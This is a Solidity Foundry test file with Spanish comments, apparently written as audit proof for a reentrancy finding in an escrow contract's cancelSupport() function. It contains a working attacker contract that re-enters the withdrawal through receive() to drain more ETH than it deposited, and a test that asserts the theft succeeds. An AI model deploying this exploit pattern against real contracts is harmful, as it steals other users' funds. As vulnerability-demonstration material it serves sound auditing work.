// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/06_ProjectEscrow.sol";

// Contrato atacante que explota el reentrancy en cancelSupport()
contract ReentrancyAttacker {
    ProjectEscrow public target;
    uint256 public attackCount;
    uint256 public constant MAX_ATTACKS = 3;

    constructor(address _target) {
        target = ProjectEscrow(_target);
    }

    // El atacante contribuye con su ETH para tener saldo, luego inicia el reentrancy
    function attack() external payable {
        // Contribuye con el ETH recibido (o el que ya tiene el contrato)
        uint256 contribution = address(this).balance;
        target.supportProject{value: contribution}();
        target.cancelSupport();
    }

    // Cada vez que recibe ETH (durante el call externo), vuelve a llamar a cancelSupport
    receive() external payable {
        if (attackCount < MAX_ATTACKS && address(target).balance >= 1 ether) {
            attackCount++;
            target.cancelSupport();
        }
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}

contract Test06_ProjectEscrow is Test {
    ProjectEscrow public escrow;
    ReentrancyAttacker public attacker;
    address public owner;
    address public victim;

    function setUp() public {
        owner   = makeAddr("owner");
        victim  = makeAddr("victim");

        vm.prank(owner);
        escrow = new ProjectEscrow();

        // Victor contribuye 3 ether para que haya liquidez en el contrato
        vm.deal(victim, 3 ether);
        vm.prank(victim);
        escrow.supportProject{value: 3 ether}();

        // Deploy del atacante
        attacker = new ReentrancyAttacker(address(escrow));
        vm.deal(address(attacker), 1 ether);
    }

    /// @notice C-06-01: Reentrancy en cancelSupport. El atacante contribuye 1 ether
    ///         y puede retirar más de 1 ether gracias al reentrancy.
    function test_reentrancy_cancelSupport_drainsMoreThanDeposited() public {
        uint256 escrowBalanceBefore = address(escrow).balance;
        uint256 attackerBalanceBefore = address(attacker).balance;

        // El atacante lanza el ataque
        attacker.attack{value: 0}();

        uint256 stolen = address(attacker).balance - attackerBalanceBefore;
        uint256 attackerDeposit = 1 ether;

        emit log_named_uint("Escrow balance antes  ", escrowBalanceBefore);
        emit log_named_uint("Deposito del atacante ", attackerDeposit);
        emit log_named_uint("ETH robado por atacante", stolen);
        emit log_named_uint("Reentrancies ejecutadas", attacker.attackCount());

        // El atacante sacó MÁS de lo que depositó
        assertGt(stolen, attackerDeposit, "Atacante robo mas de lo que deposito (reentrancy)");
        // El escrow perdió más de lo que el atacante depositó
        assertLt(
            address(escrow).balance,
            escrowBalanceBefore - attackerDeposit,
            "El escrow perdio fondos de otras victimas"
        );
    }

    /// @notice Comportamiento normal sin ataque (referencia)
    function test_cancelSupport_normalFlow() public {
        address user = makeAddr("normalUser");
        vm.deal(user, 1 ether);
        vm.prank(user);
        escrow.supportProject{value: 1 ether}();

        uint256 before = user.balance;
        vm.prank(user);
        escrow.cancelSupport();

        assertEq(user.balance - before, 1 ether);
        assertEq(escrow.contributions(user), 0);
    }
}
